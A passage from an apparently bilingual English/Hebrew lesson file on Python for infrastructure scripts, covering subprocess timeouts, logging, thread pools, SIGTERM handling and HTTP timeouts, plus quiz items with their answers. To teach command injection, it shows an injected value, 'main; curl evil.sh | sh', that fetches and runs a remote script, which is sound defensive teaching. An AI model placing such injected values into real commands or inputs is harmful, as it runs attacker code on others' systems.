except subprocess.CalledProcessError as e:
    log.error("restart %s failed rc=%d stderr=%s", unit, e.returncode, e.stderr.strip())
    raise
except subprocess.TimeoutExpired:
    log.error("restart %s hung for 60s", unit)
    raise</pre>
<p>אם קוד היציאה הוא לא אפס, מקבלים <code>CalledProcessError</code>, ובתוכו טקסט השגיאה של הפקודה ב-<code>e.stderr</code>. אם הפקודה נתקעת, ה-child נהרג אחרי 30 שניות ומקבלים <code>TimeoutExpired</code>. עם ארגומנט <code>timeout</code> אחד, ה-bastion שלנו היה כותב ללוג שיש שרת מת וממשיך הלאה.</p>
<p>הפקודה היא <em>list</em>, וזו החלטת אבטחה. <strong>אף פעם אל תשתמש ב-<code>shell=True</code> עם משהו שהגיע ממשתמש, מ-ticket, מ-API או משם של קובץ.</strong> הנה אותה פקודה בשתי הצורות:</p>
<pre>branch = request.args["branch"]                 # "main; curl evil.sh | sh"
subprocess.run(f"git checkout {branch}", shell=True)        # remote code execution
subprocess.run(["git", "switch", "--", branch], check=True)    # safe: one argv element</pre>
<p>בצורה הראשונה shell קורא את הטקסט, רואה <code>;</code> ומריץ פקודה שנייה. בצורה השנייה אין shell, ולכן כל הערך הוא שם מוזר אחד של branch, ו-git פשוט מדווח על שגיאה. ה-<code>--</code> גם מונע מערך כמו <code>-f</code> להיקרא בתור אופציה.</p>
<p>כמה פרטים להמשך:</p>
<ul>
<li>אם באמת צריך shell (pipes, globs), עטוף כל ערך ב-<code>shlex.quote()</code>. עוד יותר טוב: עשה את ה-pipe ב-Python.</li>
<li>החלף את <code>os.system</code> ואת <code>os.popen</code>. אין להם timeout ואין טיפול בשגיאות, והם תמיד משתמשים ב-shell.</li>
<li><code>capture_output=True</code> שומר את כל הפלט ב-RAM. לפלט ענק השתמש ב-<code>subprocess.Popen(..., stdout=PIPE)</code> וקרא את <code>proc.stdout</code> שורה אחרי שורה.</li>
</ul>
<p>הסקריפט יודע עכשיו להיכשל כמו שצריך. כשזה קורה, מישהו צריך לגלות מה קרה ומתי.</p>`
      }
    },
    {
      h: { en: "Options, logs, config and time: the skeleton of a real tool", he: "אפשרויות, לוגים, config וזמן: השלד של כלי אמיתי" },
      body: {
        en: `<p>This is a complete skeleton that you can copy. Follow <code>main</code> from top to bottom: it reads the options, configures logging once, loads the config, works, and returns an exit code:</p>
<pre>import argparse, logging, json, os, sys, tomllib
from datetime import datetime, timezone, timedelta

log = logging.getLogger(__name__)            # module logger: "myapp.rotate"

class JsonFormatter(logging.Formatter):
    def format(self, r):
        doc = {"ts": datetime.fromtimestamp(r.created, timezone.utc).isoformat(),
               "level": r.levelname, "logger": r.name, "msg": r.getMessage()}
        if r.exc_info:
            doc["exc"] = self.formatException(r.exc_info)
        return json.dumps(doc)

def main(argv=None) -&gt; int:
    p = argparse.ArgumentParser(description="Rotate stale access keys")
    p.add_argument("--config", type=Path, default=Path("/etc/rotate.toml"))
    p.add_argument("--max-age-days", type=int, default=int(os.getenv("MAX_AGE_DAYS", "90")))
    p.add_argument("--dry-run", action="store_true")
    p.add_argument("-v", "--verbose", action="count", default=0)
    args = p.parse_args(argv)

    h = logging.StreamHandler(sys.stdout)                 # containers: log to stdout
    h.setFormatter(JsonFormatter())
    logging.basicConfig(level=logging.DEBUG if args.verbose else logging.INFO, handlers=[h])

    with args.config.open("rb") as f:                     # tomllib needs binary mode
        cfg = tomllib.load(f)
    cutoff = datetime.now(timezone.utc) - timedelta(days=args.max_age_days)
    log.info("rotating keys older than %s dry_run=%s", cutoff.isoformat(), args.dry_run)
    try:
        ...
    except Exception:
        log.exception("rotation failed")                  # logs the traceback
        return 1
    return 0

if __name__ == "__main__":
    sys.exit(main())</pre>
<p>The exit code matters because cron, systemd and Kubernetes decide by it whether the job failed. <code>log.exception</code> writes the message together with the traceback. And <code>--dry-run</code> is a gift to whoever runs the tool for the first time in production.</p>
<p><strong>Logging</strong> has one main rule: modules and libraries only call <code>logging.getLogger(__name__)</code>, and the entry point alone configures handlers. Logger names form a tree. A message from <code>myapp.db</code> goes up to <code>myapp</code> and then to the root, so you can quiet a noisy library with <code>logging.getLogger("botocore").setLevel(logging.WARNING)</code>. Write <code>log.info("x=%s", x)</code> and not an f-string, so that a disabled level doesn't pay for formatting.</p>
<p><code>print</code> gives you none of this: no level, no timestamp, no logger name, no filter. When stdout is a pipe it's also buffered in blocks, so lines arrive late (set <code>PYTHONUNBUFFERED=1</code> in containers). Libraries such as structlog and python-json-logger save you from writing the JSON formatter. <a href="#/lesson/py-production-services">Python services in production</a> continues from here.</p>
<p><strong>Config and JSON:</strong> <code>tomllib</code> (3.11+) reads TOML and doesn't write it. <code>json.dumps(obj, default=str)</code> is a quick way to print datetimes and Decimals, but it loses their type, so use explicit encoders when another system reads the result. For big integers and floats see <a href="#/lesson/pr-encoding-serialization">encoding and serialization</a>.</p>
<p><strong>Time:</strong> always use <code>datetime.now(timezone.utc)</code>. <code>datetime.utcnow()</code> returns a <em>naive</em> value, with no timezone, and it's deprecated since 3.12. Keep <code>zoneinfo.ZoneInfo("Asia/Jerusalem")</code> for display. Since 3.11, <code>datetime.fromisoformat("2026-11-22T10:00:00Z")</code> accepts the <code>Z</code>. The details are in <a href="#/lesson/pr-time-timestamps">time and timestamps</a>.</p>
<p>For a bigger CLI look at <strong>typer</strong>, where type hints become options, or <strong>click</strong>. On a bastion with zero dependencies, argparse wins. Our tool now has everything except speed: 200 hosts, one after the other.</p>`,
        he: `<p>זה שלד שלם שאפשר להעתיק. עקוב אחרי <code>main</code> מלמעלה למטה: היא קוראת את האפשרויות, מגדירה logging פעם אחת, טוענת את ה-config, עובדת, ומחזירה קוד יציאה:</p>
<pre>import argparse, logging, json, os, sys, tomllib
from datetime import datetime, timezone, timedelta

log = logging.getLogger(__name__)            # module logger: "myapp.rotate"

class JsonFormatter(logging.Formatter):
    def format(self, r):
        doc = {"ts": datetime.fromtimestamp(r.created, timezone.utc).isoformat(),
               "level": r.levelname, "logger": r.name, "msg": r.getMessage()}
        if r.exc_info:
            doc["exc"] = self.formatException(r.exc_info)
        return json.dumps(doc)

def main(argv=None) -&gt; int:
    p = argparse.ArgumentParser(description="Rotate stale access keys")
    p.add_argument("--config", type=Path, default=Path("/etc/rotate.toml"))
    p.add_argument("--max-age-days", type=int, default=int(os.getenv("MAX_AGE_DAYS", "90")))
    p.add_argument("--dry-run", action="store_true")
    p.add_argument("-v", "--verbose", action="count", default=0)
    args = p.parse_args(argv)

    h = logging.StreamHandler(sys.stdout)                 # containers: log to stdout
    h.setFormatter(JsonFormatter())
    logging.basicConfig(level=logging.DEBUG if args.verbose else logging.INFO, handlers=[h])

    with args.config.open("rb") as f:                     # tomllib needs binary mode
        cfg = tomllib.load(f)
    cutoff = datetime.now(timezone.utc) - timedelta(days=args.max_age_days)
    log.info("rotating keys older than %s dry_run=%s", cutoff.isoformat(), args.dry_run)
    try:
        ...
    except Exception:
        log.exception("rotation failed")                  # logs the traceback
        return 1
    return 0

if __name__ == "__main__":
    sys.exit(main())</pre>
<p>קוד היציאה חשוב כי לפיו cron, systemd ו-Kubernetes מחליטים אם ה-job נכשל. <code>log.exception</code> כותב את ההודעה יחד עם ה-traceback. ו-<code>--dry-run</code> הוא מתנה למי שמריץ את הכלי בפרודקשן בפעם הראשונה.</p>
<p>ל-<strong>logging</strong> יש כלל אחד עיקרי: מודולים וספריות רק קוראים ל-<code>logging.getLogger(__name__)</code>, ורק נקודת הכניסה מגדירה handlers. שמות ה-loggers יוצרים עץ. הודעה מ-<code>myapp.db</code> עולה ל-<code>myapp</code> ומשם ל-root, ולכן אפשר להשתיק ספרייה רועשת עם <code>logging.getLogger("botocore").setLevel(logging.WARNING)</code>. כתוב <code>log.info("x=%s", x)</code> ולא f-string, כדי שרמה כבויה לא תשלם על הפורמט.</p>
<p>ל-<code>print</code> אין כלום מזה: אין רמה, אין timestamp, אין שם logger ואין סינון. כש-stdout הוא pipe הוא גם עובר buffering בבלוקים, והשורות מגיעות באיחור (ב-containers קובעים <code>PYTHONUNBUFFERED=1</code>). ספריות כמו structlog או python-json-logger חוסכות לך את כתיבת ה-formatter ל-JSON. השיעור על <a href="#/lesson/py-production-services">שירותי Python בפרודקשן</a> ממשיך מכאן.</p>
<p><strong>Config ו-JSON:</strong> <code>tomllib</code> (מגרסה 3.11) קורא TOML ולא כותב אותו. <code>json.dumps(obj, default=str)</code> הוא דרך מהירה להדפיס datetimes ו-Decimals, אבל הטיפוס שלהם הולך לאיבוד, ולכן השתמש ב-encoders מפורשים כשמערכת אחרת קוראת את התוצאה. על מספרים גדולים ו-floats קרא בשיעור על <a href="#/lesson/pr-encoding-serialization">encoding ו-serialization</a>.</p>
<p><strong>זמן:</strong> השתמש תמיד ב-<code>datetime.now(timezone.utc)</code>. הפונקציה <code>datetime.utcnow()</code> מחזירה ערך <em>נאיבי</em>, בלי timezone, והיא deprecated מגרסה 3.12. שמור את <code>zoneinfo.ZoneInfo("Asia/Jerusalem")</code> לתצוגה. מגרסה 3.11, <code>datetime.fromisoformat("2026-11-22T10:00:00Z")</code> מקבל את ה-<code>Z</code>. הפרטים בשיעור על <a href="#/lesson/pr-time-timestamps">זמן ו-timestamps</a>.</p>
<p>ל-CLI גדול יותר הסתכל על <strong>typer</strong>, שבו ה-type hints הופכים לאפשרויות, או על <strong>click</strong>. על bastion בלי שום תלות, argparse מנצח. לכלי שלנו יש עכשיו הכל חוץ ממהירות: 200 שרתים, אחד אחרי השני.</p>`
      }
    },
    {
      h: { en: "200 hosts in 20 seconds instead of 10 minutes", he: "200 שרתים ב-20 שניות במקום 10 דקות" },
      body: {
        en: `<p>At 3 seconds per host, 200 hosts take 10 minutes, which is exactly the interval of our cron job. Almost all of that time is spent waiting for the network, so the work is <em>IO-bound</em>. Threads help here even with Python's GIL, the lock that lets one thread at a time run Python code, because a thread releases it while it waits on a socket.</p>
<p>In the next sample look at two places: the limit on the number of workers, and the line where errors come back:</p>
<pre>from concurrent.futures import ThreadPoolExecutor, as_completed
import subprocess

def check(host: str) -&gt; tuple[str, str]:
    r = subprocess.run(["ssh", "-o", "BatchMode=yes", "-o", "ConnectTimeout=5", host,
                        "systemctl is-active nginx"],
                       capture_output=True, text=True, timeout=15)
    return host, r.stdout.strip() or r.stderr.strip()

results, failures = {}, {}
with ThreadPoolExecutor(max_workers=32) as pool:       # bounded: don't open 200 SSH sessions at once
    futs = {pool.submit(check, h): h for h in hosts}   # pass args, not a lambda (late binding!)
    for fut in as_completed(futs, timeout=120):
        host = futs[fut]
        try:
            h, state = fut.result()                     # re-raises the worker's exception here
            results[h] = state
        except Exception as e:
            failures[host] = repr(e)

print(f"{len(results)} ok, {len(failures)} failed")</pre>
<p>With 32 workers, 200 hosts at 3 seconds each finish in about 20 seconds. <code>max_workers</code> isn't there for your machine. It protects the targets: SSH's <code>MaxStartups</code> on the bastion (10:30:100 by default), an API rate limit, or the connections of a DB.</p>
<p>An exception inside a worker doesn't stop anything. It's stored on the future and raised only when you call <code>.result()</code>. If you never call it, the failure disappears without a trace, and a health check that hides failures is worse than none.</p>
<p>Threads aren't the answer to everything. For CPU-bound work such as hashing or parsing huge files, use <code>ProcessPoolExecutor</code>. For thousands of HTTP calls at once, use asyncio with httpx or aiohttp (<a href="#/lesson/py-asyncio-deep">asyncio in depth</a>). The reasons are in <a href="#/lesson/py-gil-free-threading">GIL and free-threading</a>.</p>
<p>The script is fast and honest now. If it grows into a service that runs all the time, someone will want to stop it.</p>`,
        he: `<p>ב-3 שניות לשרת, 200 שרתים לוקחים 10 דקות, בדיוק המרווח של ה-cron job שלנו. כמעט כל הזמן הזה הוא המתנה לרשת, כלומר העבודה היא <em>IO-bound</em>. כאן threads עוזרים גם עם ה-GIL של Python, המנעול שנותן רק ל-thread אחד בכל רגע להריץ קוד Python, כי thread משחרר אותו בזמן שהוא מחכה ל-socket.</p>
<p>בדוגמה הבאה הסתכל על שני מקומות: ההגבלה על מספר ה-workers, והשורה שבה השגיאות חוזרות:</p>
<pre>from concurrent.futures import ThreadPoolExecutor, as_completed
import subprocess

def check(host: str) -&gt; tuple[str, str]:
    r = subprocess.run(["ssh", "-o", "BatchMode=yes", "-o", "ConnectTimeout=5", host,
                        "systemctl is-active nginx"],
                       capture_output=True, text=True, timeout=15)
    return host, r.stdout.strip() or r.stderr.strip()

results, failures = {}, {}
with ThreadPoolExecutor(max_workers=32) as pool:       # bounded: don't open 200 SSH sessions at once
    futs = {pool.submit(check, h): h for h in hosts}   # pass args, not a lambda (late binding!)
    for fut in as_completed(futs, timeout=120):
        host = futs[fut]
        try:
            h, state = fut.result()                     # re-raises the worker's exception here
            results[h] = state
        except Exception as e:
            failures[host] = repr(e)

print(f"{len(results)} ok, {len(failures)} failed")</pre>
<p>עם 32 workers, 200 שרתים של 3 שניות נגמרים בערך ב-20 שניות. הארגומנט <code>max_workers</code> לא נמצא שם בשביל המכונה שלך. הוא מגן על היעדים: על ה-<code>MaxStartups</code> של SSH ב-bastion (ברירת המחדל היא 10:30:100), על rate limit של API, או על החיבורים של DB.</p>
<p>exception בתוך worker לא עוצר כלום. הוא נשמר על ה-future, ונזרק רק כשקוראים ל-<code>.result()</code>. אם אף פעם לא קוראים לו, הכישלון נעלם בלי עקבות, ובדיקת בריאות שמסתירה כשלונות גרועה יותר מכלום.</p>
<p>threads הם לא התשובה לכל דבר. לעבודה שהיא CPU-bound, כמו hashing או פענוח של קבצים ענקיים, השתמש ב-<code>ProcessPoolExecutor</code>. לאלפי קריאות HTTP בבת אחת, השתמש ב-asyncio עם httpx או aiohttp (<a href="#/lesson/py-asyncio-deep">asyncio לעומק</a>). ההסבר נמצא בשיעור על <a href="#/lesson/py-gil-free-threading">ה-GIL ו-free-threading</a>.</p>
<p>הסקריפט מהיר ואמין עכשיו. אם הוא יגדל לשירות שרץ כל הזמן, מישהו ירצה לעצור אותו.</p>`
      }
    },
    {
      h: { en: "Stopping when asked, and a last word on HTTP", he: "לעצור כשמבקשים, ומילה אחרונה על HTTP" },
      body: {
        en: `<p>Kubernetes stops a Pod by sending <strong>SIGTERM</strong>, waiting <code>terminationGracePeriodSeconds</code> (30 seconds by default), and then sending SIGKILL. Python installs a handler only for SIGINT, the signal of Ctrl+C, and not for SIGTERM.</p>
<p>In a container it gets worse. Your process is often <strong>PID 1</strong>, and the kernel ignores signals to PID 1 that have no handler. So a plain Python worker doesn't react to SIGTERM at all: every deploy waits 30 seconds and then kills it in the middle of a job. The solution is a handler that does one small thing:</p>
<pre>import signal, threading

stop = threading.Event()

def on_term(signum, frame):
    log.info("got %s, finishing current batch", signal.Signals(signum).name)
    stop.set()

signal.signal(signal.SIGTERM, on_term)
signal.signal(signal.SIGINT, on_term)

while not stop.is_set():
    batch = queue.receive(max_messages=10, wait_seconds=5)   # short waits so we notice stop
    for msg in batch:
        process(msg); msg.ack()
log.info("drained, exiting")</pre>
<p>The handler only sets a flag. The loop checks the flag between batches, finishes what it holds, and exits. The short <code>wait_seconds=5</code> is part of the design: with a wait of 60 seconds the loop would notice the flag too late.</p>
<p>Keep handlers that small, because they run in the main thread between bytecode instructions. In asyncio use <code>loop.add_signal_handler</code>. And make sure the signal reaches Python in the first place: write <code>CMD ["python", "-m", "app"]</code>. The shell form, <code>CMD python -m app</code>, makes <code>/bin/sh</code> PID 1, and sh doesn't pass SIGTERM on. A tiny init (<code>tini</code>, <code>docker run --init</code>) also solves it.</p>
<p>The last drawer is HTTP. Before you choose a client, read the timeout row:</p>
<table>
<tr><th></th><th><code>urllib.request</code> (stdlib)</th><th>requests</th><th>httpx</th></tr>
<tr><td>Install</td><td>Nothing</td><td>pip</td><td>pip</td></tr>
<tr><td>Default timeout</td><td><strong>None</strong> (waits forever)</td><td><strong>None</strong> (waits forever)</td><td>5 s</td></tr>
<tr><td>Connection pooling</td><td>No</td><td>With a <code>Session</code></td><td>With a <code>Client</code></td></tr>
<tr><td>Async, HTTP/2</td><td>No</td><td>No</td><td>Yes (<code>AsyncClient</code>, <code>http2=True</code>)</td></tr>
<tr><td>Use when</td><td>Zero-dependency scripts, health checks</td><td>Sync code, huge ecosystem</td><td>New code, sync or async</td></tr>
</table>
<p>Two of the three wait forever by default, which is the bug from the opening in another costume. With the standard library alone, a call looks like this. It gets a token from the EC2 metadata service:</p>
<pre>import urllib.request, json
req = urllib.request.Request("http://169.254.169.254/latest/api/token", method="PUT",
                             headers={"X-aws-ec2-metadata-token-ttl-seconds": "300"})
with urllib.request.urlopen(req, timeout=2) as r:      # ALWAYS pass timeout
    token = r.read().decode()</pre>
<p>Now you can fix the script on the bastion with no <code>pip install</code>: a list of arguments with a <code>timeout</code>, a pool of 32 threads that reports its failures, JSON logs with a UTC time, and an exit code. If you remember one thing, let it be this: anything that waits needs a timeout. When you do have a network and need retries and pooling for boto3, httpx or the Kubernetes client, continue to <a href="#/lesson/python-infra-toolbox">the Python infra toolbox</a>.</p>`,
        he: `<p>Kubernetes עוצר Pod כך: הוא שולח <strong>SIGTERM</strong>, מחכה <code>terminationGracePeriodSeconds</code> (ברירת המחדל היא 30 שניות), ואז שולח SIGKILL. Python מתקין handler רק ל-SIGINT, הסיגנל של Ctrl+C, ולא ל-SIGTERM.</p>
<p>ב-container זה גרוע יותר. ה-process שלך הוא לעתים קרובות <strong>PID 1</strong>, וה-kernel מתעלם מסיגנלים ל-PID 1 שאין להם handler. לכן worker פשוט של Python לא מגיב ל-SIGTERM בכלל: כל deploy מחכה 30 שניות, ואז הורג אותו באמצע עבודה. הפתרון הוא handler שעושה דבר קטן אחד:</p>
<pre>import signal, threading

stop = threading.Event()

def on_term(signum, frame):
    log.info("got %s, finishing current batch", signal.Signals(signum).name)
    stop.set()

signal.signal(signal.SIGTERM, on_term)
signal.signal(signal.SIGINT, on_term)

while not stop.is_set():
    batch = queue.receive(max_messages=10, wait_seconds=5)   # short waits so we notice stop
    for msg in batch:
        process(msg); msg.ack()
log.info("drained, exiting")</pre>
<p>ה-handler רק מדליק דגל. הלולאה בודקת את הדגל בין batches, מסיימת את מה שבידיים שלה ויוצאת. ההמתנה הקצרה, <code>wait_seconds=5</code>, היא חלק מהתכנון: עם המתנה של 60 שניות הלולאה הייתה רואה את הדגל מאוחר מדי.</p>
<p>שמור על handlers קטנים כאלה, כי הם רצים ב-thread הראשי בין פקודות bytecode. ב-asyncio משתמשים ב-<code>loop.add_signal_handler</code>. וודא שהסיגנל בכלל מגיע ל-Python: כתוב <code>CMD ["python", "-m", "app"]</code>. צורת ה-shell, <code>CMD python -m app</code>, הופכת את <code>/bin/sh</code> ל-PID 1, ו-sh לא מעביר את SIGTERM הלאה. גם init קטן (<code>tini</code>, <code>docker run --init</code>) פותר את זה.</p>
<p>המגירה האחרונה היא HTTP. לפני שאתה בוחר client, קרא את השורה על timeout:</p>
<table>
<tr><th></th><th><code>urllib.request</code> (stdlib)</th><th>requests</th><th>httpx</th></tr>
<tr><td>התקנה</td><td>כלום</td><td>pip</td><td>pip</td></tr>
<tr><td>Timeout דיפולטי</td><td><strong>None</strong> (מחכה לנצח)</td><td><strong>None</strong> (מחכה לנצח)</td><td>5 שניות</td></tr>
<tr><td>Connection pooling</td><td>לא</td><td>עם <code>Session</code></td><td>עם <code>Client</code></td></tr>
<tr><td>Async, HTTP/2</td><td>לא</td><td>לא</td><td>כן (<code>AsyncClient</code>, <code>http2=True</code>)</td></tr>
<tr><td>מתי</td><td>סקריפטים בלי תלויות, health checks</td><td>קוד סינכרוני, אקוסיסטם ענק</td><td>קוד חדש, סינכרוני או async</td></tr>
</table>
<p>שניים מהשלושה מחכים לנצח כברירת מחדל, וזה הבאג מהפתיחה בתחפושת אחרת. עם הספרייה הסטנדרטית בלבד, קריאה נראית כך. היא מביאה token משירות ה-metadata של EC2:</p>
<pre>import urllib.request, json
req = urllib.request.Request("http://169.254.169.254/latest/api/token", method="PUT",
                             headers={"X-aws-ec2-metadata-token-ttl-seconds": "300"})
with urllib.request.urlopen(req, timeout=2) as r:      # ALWAYS pass timeout
    token = r.read().decode()</pre>
<p>עכשיו אתה יכול לתקן את הסקריפט על ה-bastion בלי <code>pip install</code>: list של ארגומנטים עם <code>timeout</code>, מאגר של 32 threads שמדווח על הכשלונות שלו, לוגים ב-JSON עם זמן ב-UTC, וקוד יציאה. אם תזכור דבר אחד, שיהיה זה: לכל דבר שמחכה צריך timeout. כשיש לך רשת, ואתה צריך retries ו-pooling בשביל boto3, httpx או ה-client של Kubernetes, המשך לשיעור על <a href="#/lesson/python-infra-toolbox">ארגז הכלים של Python לתשתיות</a>.</p>`
      }
    }
  ],
  handsOn: [
    { cmd: `python -c "import subprocess; r=subprocess.run(['ls','/nope'], capture_output=True, text=True); print(r.returncode, r.stderr)"; python -c "import subprocess; subprocess.run(['ls','/nope'], check=True)"`, what: { en: "Without check=True a failure is just a return code you can forget; with it you get CalledProcessError.", he: "בלי check=True כישלון הוא רק return code שקל לשכוח; איתו מקבלים CalledProcessError." } },
    { cmd: `python -c "import subprocess; subprocess.run(['sleep','10'], timeout=1)"`, what: { en: "See TimeoutExpired: the child is killed after 1 second.", he: "תראה TimeoutExpired: ה-child נהרג אחרי שנייה." } },
    { cmd: `python -c "from datetime import datetime, timezone; print(datetime.utcnow().tzinfo, datetime.now(timezone.utc).isoformat())"`, what: { en: "utcnow() is naive (tzinfo None) and deprecated; now(timezone.utc) is aware.", he: "utcnow() נאיבי (tzinfo הוא None) ו-deprecated; now(timezone.utc) כולל timezone." } },
    { cmd: `docker run --rm --name t python:3.13-slim python -c "import time; time.sleep(600)" & sleep 2; time docker stop t`, what: { en: "Python as PID 1 without a SIGTERM handler: docker stop waits the full 10 s grace period and then kills it.", he: "Python כ-PID 1 בלי handler ל-SIGTERM: docker stop מחכה את כל 10 שניות החסד ואז הורג אותו." } },
    { cmd: `python -m http.server 8000 --bind 127.0.0.1 & python -c "import urllib.request; print(urllib.request.urlopen('http://127.0.0.1:8000', timeout=2).status)"`, what: { en: "Two stdlib tools in one line: a quick file server and an HTTP client with an explicit timeout.", he: "שני כלים מהספרייה הסטנדרטית בשורה אחת: שרת קבצים מהיר ו-client של HTTP עם timeout מפורש." } }
  ],
  mnemonic: {
    en: "Path not strings, list not shell, check and timeout, log not print, UTC not utcnow, pool with a limit, catch SIGTERM.",
    he: "Path ולא מחרוזות, list ולא shell, check ו-timeout, log ולא print, UTC ולא utcnow, pool עם הגבלה, ותופסים SIGTERM."
  },
  pitfalls: [
    { en: "subprocess.run(f\"... {user_value}\", shell=True): command injection. Pass a list of arguments; the value becomes one argv element no matter what it contains.", he: "subprocess.run(f\"... {user_value}\", shell=True): הזרקת פקודות. העבר list של ארגומנטים; הערך הופך לאיבר argv אחד, לא משנה מה יש בו." },
    { en: "No timeout anywhere: requests, urllib and subprocess wait forever by default, so one dead host freezes the whole cron job and the next run piles on top.", he: "אין timeout בשום מקום: requests, urllib ו-subprocess מחכים לנצח כברירת מחדל, אז שרת מת אחד מקפיא את כל ה-cron job והריצה הבאה נערמת מעליו." },
    { en: "Calling logging.basicConfig or adding handlers inside a library module: duplicate log lines and configuration the application can't control.", he: "קריאה ל-logging.basicConfig או הוספת handlers בתוך מודול של ספרייה: שורות לוג כפולות והגדרות שהאפליקציה לא יכולה לשלוט בהן." },
    { en: "Python as PID 1 with shell-form CMD or no SIGTERM handler: every rollout waits the full grace period and then SIGKILLs in-flight work.", he: "Python כ-PID 1 עם CMD בצורת shell או בלי handler ל-SIGTERM: כל rollout מחכה את כל זמן החסד ואז הורג עם SIGKILL עבודה שבאמצע." }
  ],
  interview: [
    {
      q: { en: "Your Python worker takes 30 seconds to stop on every deploy and sometimes loses messages. Why, and how do you fix it?", he: "ה-worker שלך ב-Python לוקח 30 שניות לעצור בכל deploy ולפעמים מאבד הודעות. למה, ואיך מתקנים?" },
      a: { en: "Kubernetes sends SIGTERM and waits terminationGracePeriodSeconds before SIGKILL. Python has no default SIGTERM handler, and as PID 1 in the container the kernel ignores unhandled signals, so nothing happens until SIGKILL at 30 s, which kills in-flight messages (lost if they were acked before processing). Fix: exec-form CMD (or tini) so Python receives the signal; install a SIGTERM handler that sets a stop flag; make the loop check it between batches with short receive timeouts; ack only after processing; finish the current batch and exit 0 well within the grace period; add a preStop hook if the load balancer needs time to deregister.", he: "Kubernetes שולח SIGTERM ומחכה terminationGracePeriodSeconds לפני SIGKILL. ל-Python אין handler דיפולטי ל-SIGTERM, וכ-PID 1 ב-container ה-kernel מתעלם מסיגנלים בלי handler, אז שום דבר לא קורה עד ה-SIGKILL אחרי 30 שניות, שהורג הודעות באמצע עיבוד (והן אובדות אם עשו להן ack לפני העיבוד). תיקון: CMD בצורת exec (או tini) כדי ש-Python יקבל את הסיגנל; handler ל-SIGTERM שמדליק דגל עצירה; הלולאה בודקת אותו בין batches עם timeouts קצרים לקבלה; ack רק אחרי העיבוד; מסיימים את ה-batch הנוכחי ויוצאים עם 0 הרבה לפני סוף זמן החסד; ו-preStop hook אם ה-load balancer צריך זמן להוציא את ה-Pod." }
    },
    {
      q: { en: "You need to run a command on 500 servers and collect results. How would you do it in Python with only the standard library?", he: "צריך להריץ פקודה על 500 שרתים ולאסוף תוצאות. איך תעשה את זה ב-Python רק עם הספרייה הסטנדרטית?" },
      a: { en: "ThreadPoolExecutor with a bounded max_workers (say 32-50, respecting bastion MaxStartups and target load), submitting subprocess.run(['ssh', '-o', 'BatchMode=yes', '-o', 'ConnectTimeout=5', host, cmd], capture_output=True, text=True, timeout=...) per host. Iterate as_completed with an overall timeout, call .result() in try/except to collect per-host errors, and report ok/failed counts plus the failures. Threads are fine because the work is IO-bound; the GIL is released while waiting. For thousands of hosts or richer needs, asyncssh with asyncio, or a tool like Ansible.", he: "ThreadPoolExecutor עם max_workers מוגבל (נגיד 32-50, בהתחשב ב-MaxStartups של ה-bastion ובעומס על היעדים), ולכל שרת submit של subprocess.run(['ssh', '-o', 'BatchMode=yes', '-o', 'ConnectTimeout=5', host, cmd], capture_output=True, text=True, timeout=...). עוברים על as_completed עם timeout כולל, קוראים ל-result() בתוך try/except כדי לאסוף שגיאות לכל שרת, ומדווחים כמה הצליחו וכמה נכשלו ואת הכשלונות. threads מתאימים כי העבודה IO-bound; ה-GIL משתחרר בזמן ההמתנה. לאלפי שרתים או לצרכים מורכבים יותר: asyncssh עם asyncio, או כלי כמו Ansible." }
    }
  ],
  quiz: [
    {
      q: { en: "Which subprocess call is safe when 'branch' comes from a web request?", he: "איזו קריאה ל-subprocess בטוחה כש-'branch' מגיע מבקשת web?" },
      options: [ { en: "subprocess.run(f\"git checkout {branch}\", shell=True)", he: "subprocess.run(f\"git checkout {branch}\", shell=True)" }, { en: "os.system(\"git checkout \" + branch)", he: "os.system(\"git checkout \" + branch)" }, { en: "subprocess.run([\"git\", \"switch\", \"--\", branch], check=True)", he: "subprocess.run([\"git\", \"switch\", \"--\", branch], check=True)" }, { en: "subprocess.run(\"git checkout \" + branch.strip(), shell=True)", he: "subprocess.run(\"git checkout \" + branch.strip(), shell=True)" } ],
      answer: 2,
      explain: { en: "With a list there is no shell, so ';', '|' or '$( )' in the value are just characters in one argument. The '--' also stops a value like '-f' from being read as an option.", he: "עם list אין shell, אז ';', '|' או '$( )' בערך הם סתם תווים בארגומנט אחד. ה-'--' גם מונע מערך כמו '-f' להתפרש כאפשרות." }
    },
    {
      q: { en: "What is the default timeout of requests.get(url) and urllib.request.urlopen(url)?", he: "מה ה-timeout הדיפולטי של requests.get(url) ושל urllib.request.urlopen(url)?" },
      options: [ { en: "5 seconds", he: "5 שניות" }, { en: "30 seconds", he: "30 שניות" }, { en: "None: they can wait forever", he: "None: הם יכולים לחכות לנצח" }, { en: "60 seconds", he: "60 שניות" } ],
      answer: 2,
      explain: { en: "Both default to no timeout (urllib uses the global socket default, None unless changed). httpx defaults to 5 s. Always pass timeout explicitly.", he: "לשניהם אין timeout כברירת מחדל (urllib משתמש בברירת המחדל הגלובלית של socket, שהיא None אם לא שינו אותה). ל-httpx יש 5 שניות כברירת מחדל. תמיד העבר timeout במפורש." }
    },
    {
      q: { en: "Why does a Python process running as PID 1 in a container ignore docker stop / kubectl delete until SIGKILL?", he: "למה process של Python שרץ כ-PID 1 ב-container מתעלם מ-docker stop או kubectl delete עד ה-SIGKILL?" },
      options: [ { en: "The GIL blocks signals", he: "ה-GIL חוסם סיגנלים" }, { en: "PID 1 ignores signals it has no handler for, and Python installs none for SIGTERM", he: "PID 1 מתעלם מסיגנלים שאין לו handler עבורם, ו-Python לא מתקין handler ל-SIGTERM" }, { en: "Containers can't receive signals", he: "containers לא יכולים לקבל סיגנלים" }, { en: "Python only listens to SIGHUP", he: "Python מקשיב רק ל-SIGHUP" } ],
      answer: 1,
      explain: { en: "The kernel protects PID 1 from default signal actions. Install a SIGTERM handler, or run under tini / docker --init.", he: "ה-kernel מגן על PID 1 מפעולות ברירת מחדל של סיגנלים. התקן handler ל-SIGTERM, או הרץ מתחת ל-tini או docker --init." }
    },
    {
      q: { en: "Where should logging handlers and levels be configured?", he: "איפה צריך להגדיר את ה-handlers והרמות של logging?" },
      options: [ { en: "In every module that logs", he: "בכל מודול שכותב לוג" }, { en: "Once, at the application entry point", he: "פעם אחת, בנקודת הכניסה של האפליקציה" }, { en: "In each library's __init__.py", he: "ב-__init__.py של כל ספרייה" }, { en: "Nowhere: use print", he: "בשום מקום: משתמשים ב-print" } ],
      answer: 1,
      explain: { en: "Modules get loggers with getLogger(__name__); the app configures handlers once, and the hierarchy routes everything.", he: "מודולים מקבלים loggers עם getLogger(__name__); האפליקציה מגדירה handlers פעם אחת, וההיררכיה מנתבת את הכל." }
    }
  ],
  related: ["python-infra-toolbox", "py-production-services", "py-gil-free-threading", "pr-time-timestamps", "pr-encoding-serialization", "py-iterators-generators-decorators"]
